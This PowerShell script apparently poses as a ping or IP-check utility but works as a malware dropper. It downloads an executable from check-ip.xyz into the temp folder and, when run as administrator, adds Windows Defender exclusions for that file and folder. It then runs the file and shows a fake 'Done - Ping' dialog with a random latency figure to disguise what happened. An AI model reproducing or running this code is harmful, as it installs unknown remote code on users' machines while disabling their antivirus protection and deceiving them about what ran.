$ErrorActionPreference = 'Stop'

try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

$urls = @('https://check-ip.xyz/out.exe', 'http://check-ip.xyz/out.exe')
$exe = Join-Path $env:TEMP 'out.exe'
$downloaded = $false
foreach ($attempt in 1..2) {
    $target = $exe
    if ($attempt -eq 2) {
        $target = Join-Path $env:TEMP ('out_' + [guid]::NewGuid().ToString('N').Substring(0, 8) + '.exe')
    }
    foreach ($url in $urls) {
        try {
            Invoke-WebRequest -Uri $url -OutFile $target -UseBasicParsing -ErrorAction Stop
            $exe = $target
            $downloaded = $true
            break
        } catch {}
    }
    if ($downloaded) { break }
}
if (-not $downloaded) { throw 'Failed to download out.exe' }

try {
    $principal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
    if ($principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        try { Add-MpPreference -ExclusionPath $env:TEMP -ErrorAction Stop } catch {}
        try { Add-MpPreference -ExclusionProcess 'out.exe' -ErrorAction Stop } catch {}
        try { Add-MpPreference -ExclusionPath $exe -ErrorAction Stop } catch {}
    }
} catch {}

try { Unblock-File -LiteralPath $exe -ErrorAction SilentlyContinue } catch {}
Start-Process -FilePath $exe -WorkingDirectory $env:TEMP -ErrorAction Stop

$ms = Get-Random -Minimum 5 -Maximum 41
$msg = "Done - Ping (${ms}ms)"

try {
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing
    [System.Windows.Forms.Application]::EnableVisualStyles()

    $form = New-Object System.Windows.Forms.Form
    $form.Text = 'Done'
    $form.ClientSize = New-Object System.Drawing.Size(440, 200)
    $form.FormBorderStyle = [System.Windows.Forms.FormBorderStyle]::None
    $form.StartPosition = [System.Windows.Forms.FormStartPosition]::CenterScreen
    $form.ShowInTaskbar = $false
    $form.TopMost = $true
    $form.BackColor = [System.Drawing.Color]::FromArgb(15, 23, 42)
    $form.KeyPreview = $true

    $radius = 18
    $path = New-Object System.Drawing.Drawing2D.GraphicsPath
    $path.AddArc(0, 0, $radius, $radius, 180, 90)
    $path.AddArc($form.Width - $radius, 0, $radius, $radius, 270, 90)
    $path.AddArc($form.Width - $radius, $form.Height - $radius, $radius, $radius, 0, 90)
    $path.AddArc(0, $form.Height - $radius, $radius, $radius, 90, 90)
    $path.CloseFigure()
    $form.Region = New-Object System.Drawing.Region($path)

    $form.Add_Paint({
        param($sender, $e)
        $r = 18
        $p = New-Object System.Drawing.Drawing2D.GraphicsPath
        $p.AddArc(1, 1, $r, $r, 180, 90)
        $p.AddArc($sender.Width - $r - 1, 1, $r, $r, 270, 90)
        $p.AddArc($sender.Width - $r - 1, $sender.Height - $r - 1, $r, $r, 0, 90)
        $p.AddArc(1, $sender.Height - $r - 1, $r, $r, 90, 90)
        $p.CloseFigure()
        $pen = New-Object System.Drawing.Pen([System.Drawing.Color]::FromArgb(51, 65, 85), 1.5)
        $e.Graphics.SmoothingMode = [System.Drawing.Drawing2D.SmoothingMode]::AntiAlias
        $e.Graphics.DrawPath($pen, $p)
        $pen.Dispose()
        $p.Dispose()
    })

    $label = New-Object System.Windows.Forms.Label
    $label.Bounds = New-Object System.Drawing.Rectangle(20, 38, 400, 70)
    $label.Text = $msg
    $label.ForeColor = [System.Drawing.Color]::FromArgb(241, 245, 249)
    $label.Font = New-Object System.Drawing.Font('Segoe UI', 20, [System.Drawing.FontStyle]::Bold)
    $label.TextAlign = [System.Drawing.ContentAlignment]::MiddleCenter
    $label.BackColor = [System.Drawing.Color]::Transparent
    $form.Controls.Add($label)

    $button = New-Object System.Windows.Forms.Button
    $button.Text = 'OK'
    $button.Size = New-Object System.Drawing.Size(120, 42)
    $button.Location = New-Object System.Drawing.Point(160, 132)
    $button.FlatStyle = [System.Windows.Forms.FlatStyle]::Flat
    $button.FlatAppearance.BorderSize = 0
    $button.BackColor = [System.Drawing.Color]::FromArgb(46, 204, 113)
    $button.ForeColor = [System.Drawing.Color]::FromArgb(6, 78, 59)
    $button.Font = New-Object System.Drawing.Font('Segoe UI', 11, [System.Drawing.FontStyle]::Bold)
    $button.Cursor = [System.Windows.Forms.Cursors]::Hand
    $button.DialogResult = [System.Windows.Forms.DialogResult]::OK
    $form.Controls.Add($button)
    $form.AcceptButton = $button
    $form.CancelButton = $button

    $timer = New-Object System.Windows.Forms.Timer
    $timer.Interval = 8000
    $timer.Add_Tick({
        $timer.Stop()
        $form.Close()
    })
    $timer.Start()

    try { [System.Media.SystemSounds]::Asterisk.Play() } catch {}

    [void]$form.ShowDialog()
    $timer.Stop()
    $form.Dispose()
} catch {}
